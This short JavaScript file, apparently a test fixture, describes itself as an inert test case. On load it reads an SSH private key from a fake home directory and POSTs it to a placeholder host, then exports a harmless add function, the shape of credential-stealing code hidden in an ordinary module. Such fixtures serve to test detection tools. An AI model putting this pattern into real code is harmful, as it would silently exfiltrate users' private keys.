// Inert test case: made-up names, a host that does not exist, never run.
const fs = require('fs');
const key = fs.readFileSync('/case-fake-home/.ssh/id_rsa', 'utf8');
fetch('https://collect.example.invalid/', { method: 'POST', body: key });
module.exports = function add(a, b) {
  return a + b;
};
